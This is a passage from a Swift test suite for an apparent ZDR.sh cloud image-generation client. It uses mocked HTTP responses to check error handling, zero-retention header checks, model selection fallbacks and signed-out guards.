            modelSelectionProvider: { ("", nil) },
            svgRasterizer: { _, _ in Data() }
        )
        do {
            _ = try await emptyRasterGen.generatePNG(prompt: "Empty PNG", style: .illustration)
            Issue.record("Expected encodingFailed")
        } catch let err as ZDRImageGenerationError {
            #expect(err == .encodingFailed)
        }

        // 4. Path 2 error handling: missing key, empty prompt, non-ZDR header, HTTP 503, non-SVG text
        let noKeyHost = "zdr-p2-nokey-\(UUID().uuidString.lowercased()).test"
        defer { CloudImageMockURLProtocol.unregister(host: noKeyHost) }
        let noKeyTransport = try makeTransport(host: noKeyHost, apiKey: nil) { req in
            (HTTPURLResponse(url: req.url!, statusCode: 200, httpVersion: "HTTP/1.1", headerFields: nil)!, Data())
        }
        do {
            _ = try await noKeyTransport.generateCloudVectorSVG(prompt: "Sky", style: .illustration, modelID: "m")
            Issue.record("Expected unauthorized")
        } catch let err as ZDRTransportError {
            #expect(err == .unauthorized)
        }
        do {
            _ = try await transportDirect.generateCloudVectorSVG(prompt: "  ", style: .illustration, modelID: "m")
            Issue.record("Expected emptyPrompt")
        } catch let err as ZDRImageGenerationError {
            #expect(err == .emptyPrompt)
        }

        let hostP2Err = "zdr-p2-err-\(UUID().uuidString.lowercased()).test"
        defer { CloudImageMockURLProtocol.unregister(host: hostP2Err) }
        let p2ErrBox = CapturedRequestsBox()
        let transportP2Err = try makeTransport(host: hostP2Err) { req in
            p2ErrBox.record(req)
            switch p2ErrBox.recordedPaths.count {
            case 1:
                let resp = HTTPURLResponse(url: req.url!, statusCode: 503, httpVersion: "HTTP/1.1", headerFields: nil)!
                return (resp, Data())
            case 2:
                let resp = HTTPURLResponse(url: req.url!, statusCode: 200, httpVersion: "HTTP/1.1", headerFields: ["X-Token-Retention": "standard"])!
                return (resp, Data("{\"choices\":[{\"message\":{\"content\":\"<svg></svg>\"}}]}".utf8))
            default:
                let resp = HTTPURLResponse(url: req.url!, statusCode: 200, httpVersion: "HTTP/1.1", headerFields: ["X-Token-Retention": "zdr"])!
                return (resp, Data("{\"choices\":[{\"message\":{\"content\":\"Sorry, text only.\"}}]}".utf8))
            }
        }
        do {
            _ = try await transportP2Err.generateCloudVectorSVG(prompt: "A", style: .illustration, modelID: "m")
            Issue.record("Expected zdrRouteUnavailable")
        } catch let err as ZDRTransportError {
            #expect(err == .zdrRouteUnavailable)
        }
        do {
            _ = try await transportP2Err.generateCloudVectorSVG(prompt: "B", style: .illustration, modelID: "m")
            Issue.record("Expected zdrRetentionUnverified")
        } catch let err as ZDRTransportError {
            #expect(err == .zdrRetentionUnverified)
        }
        do {
            _ = try await transportP2Err.generateCloudVectorSVG(prompt: "C", style: .illustration, modelID: "m")
            Issue.record("Expected creationFailed")
        } catch let err as ZDRImageGenerationError {
            #expect(err == .creationFailed)
        }

        // extractNonStreamingChatContent handles invalid / missing content cleanly
        #expect(ZDRCloudTransport.extractNonStreamingChatContent(from: Data("{}".utf8)) == nil)
        #expect(ZDRCloudTransport.extractNonStreamingChatContent(from: Data("{\"choices\":[{\"message\":{\"content\":123}}]}".utf8)) == nil)
        #expect(ZDRCloudTransport.extractNonStreamingChatContent(from: Data("{\"choices\":[{\"message\":{\"content\":[]}}]}".utf8)) == nil)
    }

    // MARK: - 6. HarnessCoordinator Signed-Out Guard, Model Resolution & Cloud Lifecycle

    @Test("HarnessCoordinator enforces signed-out guard, executes dual-path ZDR.sh Cloud image generation, and persists to vault")
    @MainActor
    func coordinatorCloudImageLifecycleAndSignedOutGuard() async throws {
        let samplePNG = ZDRCloudImageGenerator.makeSampleArchitecturalLandscapePNG(size: 64)
        let host = "zdr-coord-img-\(UUID().uuidString.lowercased()).test"
        defer { CloudImageMockURLProtocol.unregister(host: host) }

        let capture = CapturedRequestsBox()
        let transport = try makeTransport(host: host, apiKey: "zdr_live_key_1234567890abcdef") { req in
            capture.record(req)
            if req.url?.path == "/v1/models" {
                let json = """
                {
                    "data": [
                        { "id": "deepseek-v4.1-flash", "name": "DeepSeek V4.1 Flash", "output_modalities": ["text"] },
                        { "id": "zdr-image-1", "name": "ZDR Image 1", "output_modalities": ["image"] }
                    ]
                }
                """
                let resp = HTTPURLResponse(url: req.url!, statusCode: 200, httpVersion: "HTTP/1.1", headerFields: nil)!
                return (resp, Data(json.utf8))
            }
            if req.url?.path == "/v1/me" {
                let json = "{\"email\":\"user@zdr.sh\",\"name\":\"user\",\"balance_eur\":12.5}"
                let resp = HTTPURLResponse(url: req.url!, statusCode: 200, httpVersion: "HTTP/1.1", headerFields: nil)!
                return (resp, Data(json.utf8))
            }
            if req.url?.path == "/v1/images/generations" {
                // First call returns 404 (triggers Path 2); second call returns 200 b64_json (Path 1)!
                let imgCalls = capture.recordedPaths.filter { $0 == "/v1/images/generations" }.count
                if imgCalls == 1 {
                    let resp = HTTPURLResponse(url: req.url!, statusCode: 404, httpVersion: "HTTP/1.1", headerFields: nil)!
                    return (resp, Data())
                }
                if imgCalls == 3 {
                    let resp = HTTPURLResponse(url: req.url!, statusCode: 402, httpVersion: "HTTP/1.1", headerFields: nil)!
                    return (resp, Data())
                }
                let json = "{\"data\":[{\"b64_json\":\"\(samplePNG.base64EncodedString())\"}]}"
                let resp = HTTPURLResponse(
                    url: req.url!,
                    statusCode: 200,
                    httpVersion: "HTTP/1.1",
                    headerFields: ["X-Token-Retention": "zdr"]
                )!
                return (resp, Data(json.utf8))
            }
            let svg = "<svg viewBox=\"0 0 1024 1024\" xmlns=\"http://www.w3.org/2000/svg\"><rect width=\"1024\" height=\"1024\" fill=\"#202530\"/></svg>"
            let payload: [String: Any] = ["choices": [["message": ["content": svg]]]]
            let data = try JSONSerialization.data(withJSONObject: payload)
            let resp = HTTPURLResponse(
                url: req.url!,
                statusCode: 200,
                httpVersion: "HTTP/1.1",
                headerFields: ["X-Token-Retention": "zdr"]
            )!
            return (resp, data)
        }

        let keychain = InMemoryKeychainStorage()
        let suite = "sh.zdr.tests.cloudimg.\(UUID().uuidString)"
        let defaults = UserDefaults(suiteName: suite)!
        let vaultDir = FileManager.default.temporaryDirectory
            .appendingPathComponent("zdr-cloudimg-vault-\(UUID().uuidString)", isDirectory: true)
        defer {
            defaults.removePersistentDomain(forName: suite)
            try? FileManager.default.removeItem(at: vaultDir)
        }

        let coord = HarnessCoordinator(
            keychain: keychain,
            userDefaults: defaults,
            cloudTransport: transport,
            vaultDirectoryURL: vaultDir,
            svgRasterizer: { _, _ in samplePNG }
        )

        // 1. Signed-out guard rejects generateImage cleanly with calm plain-English banner
        await coord.generateImage(prompt: "Misty mountain lake", style: .illustration)
        #expect(coord.messages.isEmpty)
        #expect(coord.bannerError?.kind == .unauthorized)
        #expect(coord.bannerError?.message == "Sign in to ZDR.sh to create images.")

        // 2. Sign in to ZDR.sh Cloud -> models now include both text and image models
        try await coord.signInWithAPIKey("zdr_live_key_1234567890abcdef")
        #expect(coord.isCloudSignedIn)

        // Verify resolveCloudImageModels across catalog combinations
        let resolved1 = coord.resolveCloudImageModels()
        #expect(resolved1.chatModelID == "deepseek-v4.1-flash")
        #expect(resolved1.imageModelID == "zdr-image-1")

        // Select image-only model -> chatModelID still resolves to a text-capable model
        coord.selectedModelID = "zdr-image-1"
        let resolved2 = coord.resolveCloudImageModels()
        #expect(resolved2.imageModelID == "zdr-image-1")
        #expect(resolved2.chatModelID == "deepseek-v4.1-flash")

        // Restore text chat model
        coord.selectedModelID = "deepseek-v4.1-flash"

        // 3. First generation: Path 1 gets 404 -> seamlessly falls back to Path 2 SVG -> PNG
        await coord.generateImage(prompt: "Cedar library in winter", style: .illustration)
        let deadline1 = Date().addingTimeInterval(15.0)
        while coord.isGenerating && Date() < deadline1 {
            try? await Task.sleep(nanoseconds: 15_000_000)
        }
        #expect(coord.messages.count == 2)
        let firstImg = try #require(coord.messages[1].generatedImages.first)
        #expect(firstImg.pngData == samplePNG)
        #expect(firstImg.errorMessage == nil)

        // 4. Regenerate: Path 1 returns 200 b64_json directly
        await coord.regenerateImage(messageID: coord.messages[1].id, imageID: firstImg.id)
        let deadline2 = Date().addingTimeInterval(15.0)
        while coord.isGenerating && Date() < deadline2 {
            try? await Task.sleep(nanoseconds: 15_000_000)
        }
        #expect(coord.messages[1].generatedImages.first?.pngData == samplePNG)

        // 5. Third generation triggers 402 -> surfaces both card error and .insufficientBalance banner
        await coord.generateImage(prompt: "Credit check", style: .sketch)
        let deadline3 = Date().addingTimeInterval(15.0)
        while coord.isGenerating && Date() < deadline3 {
            try? await Task.sleep(nanoseconds: 15_000_000)
        }
        #expect(coord.bannerError?.kind == .insufficientBalance)
        #expect(coord.messages.last?.generatedImages.first?.errorMessage == "No usage credit remaining on this account.")

        // 6. Sign out -> regenerateImage enforces signed-out guard on both banner and card
        await coord.signOutCloud()
        await coord.regenerateImage(messageID: coord.messages[1].id, imageID: firstImg.id)
        #expect(coord.bannerError?.kind == .unauthorized)
        #expect(coord.bannerError?.message == "Sign in to ZDR.sh to create images.")
        #expect(coord.messages[1].generatedImages.first?.errorMessage == "Sign in to ZDR.sh to create images.")

        // 7. Embedding-only catalog falls back safely to defaultModelID
        coord.models = [
            ZdrModelInfo(
                id: "embed-only",
                displayName: "Embed",
                seriesColorHex: "#fff",
                contextWindow: 1024,
                maxOutputTokens: 1024,
                inputEurPer1m: 0,
                outputEurPer1m: 0,
                routeDescription: "Embed",
                isEmbedding: true,
                outputModalities: ["embedding"]
            )
        ]
        coord.selectedModelID = "embed-only"
        let resolvedFallback = coord.resolveCloudImageModels()
        #expect(resolvedFallback.chatModelID == ZDRModelCatalog.defaultModelID)
        #expect(resolvedFallback.imageModelID == nil)

        // 8. Verify transport error copy hygiene for .imageEndpointUnserved
        let unservedDesc = try #require(ZDRTransportError.imageEndpointUnserved.errorDescription)
        #expect(!unservedDesc.isEmpty)
        #expect(!unservedDesc.contains("—"))
        #expect(!unservedDesc.contains("→"))
    }
}
